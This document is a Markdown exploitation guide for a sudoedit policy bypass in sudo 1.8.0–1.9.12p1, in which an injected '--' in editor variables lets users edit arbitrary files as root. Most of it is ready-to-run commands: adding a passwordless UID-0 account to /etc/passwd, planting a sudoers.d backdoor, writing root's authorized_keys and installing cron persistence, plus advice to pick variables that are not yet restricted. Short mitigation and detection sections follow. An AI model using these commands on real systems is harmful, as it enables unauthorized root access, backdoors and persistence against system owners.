# Sudoedit Policy Bypass via Editor Environment Variable Injection

sudo 1.8.0–1.9.12p1: injecting `--` into `SUDO_EDITOR`/`VISUAL`/`EDITOR` vars causes `sudoedit` to misparse argument list → attacker edits arbitrary files w/ RunAs privileges (typically root) → bypasses sudoers file scope restriction entirely.

## Indicators

```bash
sudo --version  # Must be 1.8.0–1.9.12p1
sudo -l | grep sudoedit  # Look for: user ALL=(ALL:ALL) sudoedit /path/to/file
sudo cat /etc/sudoers | grep -E 'sudoedit|env_delete'  # Check env_delete directives
```

---

## Root Cause

Policy validation happens before `find_editor()` reads env vars. `find_editor()` builds editor command from attacker-controlled input; injecting extra `--` causes `sudo_edit()` to treat everything after injected `--` as "files to edit" — bypassing policy check.

```
Policy validation:  sudo allows "sudoedit /etc/custom/service.conf"
Editor resolution:  find_editor() reads EDITOR="vim -- /etc/passwd"
Command built:      vim -- /etc/passwd -- /etc/custom/service.conf
sudo_edit() sees:   first "--" → files to edit: /etc/passwd, /etc/custom/service.conf
```

Both files opened for editing as root despite policy authorizing only one.

---

## Exploitation

```bash
# Test w/o touching sensitive files
EDITOR='vim -- /tmp/test_bypass' sudoedit /etc/custom/service.conf
# If /tmp/test_bypass opens → vulnerable

# Priority order: SUDO_EDITOR > VISUAL > EDITOR
SUDO_EDITOR='vim -- /etc/shadow' sudoedit /etc/custom/service.conf
VISUAL='vim -- /etc/sudoers' sudoedit /etc/custom/service.conf
EDITOR='vim -- /root/.ssh/authorized_keys' sudoedit /etc/custom/service.conf
```

**High-value targets:**
```bash
# Add UID-0 user
EDITOR='vim -- /etc/passwd' sudoedit /etc/custom/service.conf
# Append: sudoedit::0:0:root:/root:/bin/bash (no password)
# Or: openssl passwd -6 -salt xyz password123 → backdoor:$6$xyz$<hash>:0:0:root:/root:/bin/bash

# Instant root via sudoers.d
EDITOR='vim -- /etc/sudoers.d/backdoor' sudoedit /etc/custom/service.conf

# SSH root access
EDITOR='vim -- /root/.ssh/authorized_keys' sudoedit /etc/custom/service.conf

# Persistence
EDITOR='vim -- /etc/cron.d/backdoor' sudoedit /etc/custom/service.conf
EDITOR='vim -- /etc/crontab' sudoedit /etc/custom/service.conf
```

```bash
# Switch to created root account (no password)
su sudoedit
```

---

## Mitigation

**Pre-patch workaround** (add to sudoers):
```
Defaults!SUDOEDIT env_delete+="SUDO_EDITOR VISUAL EDITOR"
```

**Patch:** upgrade to sudo 1.9.12p2+. Fix validates no extra `--` separators in editor arguments before parsing.

---

## Detection

- `sudoedit` invocations where `SUDO_EDITOR`/`VISUAL`/`EDITOR` contain `--`
- Audit logs showing `sudoedit` editing files outside permitted policy path
- Unexpected modifications to `/etc/passwd`, `/etc/shadow`, `/etc/sudoers`

---

## Key Takeaways

- `sudoedit` trusts user-controlled env vars to construct editor command; fails to sanitize injected `--` separators
- `--` convention (separator for options vs arguments) becomes injection vector when parser doesn't account for attacker-controlled values appearing before canonical separator — TOCTOU between policy validation + file list construction
- Any sudoers policy granting `sudoedit` to even single file = fully exploitable on affected versions
- Escalation chains: arb write to `/etc/passwd` (UID-0 user), `/etc/sudoers.d/` (instant root), `/etc/cron.d/` (persistence), `/root/.ssh/authorized_keys` (SSH root)
- Resolution order `SUDO_EDITOR` > `VISUAL` > `EDITOR` — use highest-priority var not already set/restricted
